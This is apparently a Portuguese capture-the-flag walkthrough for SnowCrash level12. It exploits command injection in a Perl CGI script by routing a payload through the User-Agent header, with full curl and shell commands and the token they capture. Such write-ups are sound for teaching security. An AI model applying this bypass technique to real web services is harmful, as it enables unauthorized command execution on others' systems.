# SnowCrash — Level12 Walkthrough (Metodologia)

## Objetivo

Explorar **command injection** em um script CGI Perl com dois filtros que dificultam o ataque: a entrada é **maiúsculada** e **cortada no primeiro espaço**.

Conceitos:

- CGI Perl e `param()`
- backticks em Perl executando shell
- contornar filtro de maiúsculas e de espaços
- usar variável de ambiente HTTP como "canal" para injetar minúsculas

---

## Reconhecimento

```bash
cat level12.pl
```

```perl
#!/usr/bin/env perl
# localhost:4646
use CGI qw{param};
print "Content-type: text/html\n\n";

sub t {
  $nn = $_[1];
  $xx = $_[0];
  $xx =~ tr/a-z/A-Z/;      # MAIÚSCULA tudo
  $xx =~ s/\s.*//;         # corta no primeiro espaço
  @output = `egrep "^$xx" /tmp/xd 2>&1`;   # injeção aqui
  ...
}
n(t(param("x"), param("y")));
```

O serviço roda como `flag12` em `localhost:4646`:

```bash
netstat -ntlp | grep 4646   # :::4646 LISTEN
```

---

## A vulnerabilidade e os obstáculos

A linha `` `egrep "^$xx" /tmp/xd` `` injeta `$xx` no shell. Mas:

1. `tr/a-z/A-Z/` transforma `getflag` em `GETFLAG` (comando inexistente).
2. `s/\s.*//` remove tudo após o primeiro espaço (sem argumentos com espaço).

Ou seja, não dá para digitar o comando diretamente no parâmetro.

---

## A ideia da exploração

Os filtros só afetam o **parâmetro `x`**. Variáveis de ambiente CGI têm **nome em maiúsculas** (não são alteradas pelo `tr`) e seus **valores são preservados**. Um header HTTP vira `HTTP_<NOME>`.

- Referenciamos `` `$HTTP_USER_AGENT` `` dentro da injeção — já está em maiúsculas, passa intacto pelo `tr` e não tem espaço.
- O valor de `$HTTP_USER_AGENT` nós controlamos pelo header `User-Agent`.

Detalhe importante: a **expansão** de uma variável no shell **não re-interpreta** `>` nem `;`. Então não adianta pôr `getflag>/tmp/out` no header. A solução é apontar a variável para um **script** que criamos, e deixar a injeção executá-lo.

---

## Exploração

```bash
# 1) script que faz o trabalho, rodando como flag12
printf '#!/bin/sh\ngetflag > /tmp/f12out 2>&1\nchmod 666 /tmp/f12out\n' > /tmp/x12
chmod 755 /tmp/x12

# 2) injeção: x = `$HTTP_USER_AGENT` ; User-Agent aponta para o script
curl -s "http://localhost:4646/?x=%60%24HTTP_USER_AGENT%60&y=1" -A "/tmp/x12"

# 3) ler o resultado
cat /tmp/f12out
```

`%60` = backtick, `%24` = `$`. A injeção vira `egrep "^`$HTTP_USER_AGENT`" ...`, o shell expande para `/tmp/x12`, que roda como flag12.

Resultado:

```
Check flag.Here is your token : g1qKMiRpXf53AWhDaU7FEkczr
```

---

## Token obtido

**Token (level13):** `g1qKMiRpXf53AWhDaU7FEkczr`

---

## Conceito aprendido

Filtros de sanitização por transformação (maiúsculas, corte de espaços) não impedem injeção: o atacante usa canais laterais (variáveis de ambiente, arquivos) para reintroduzir o conteúdo bloqueado. A defesa correta é não construir comandos de shell com entrada do usuário.
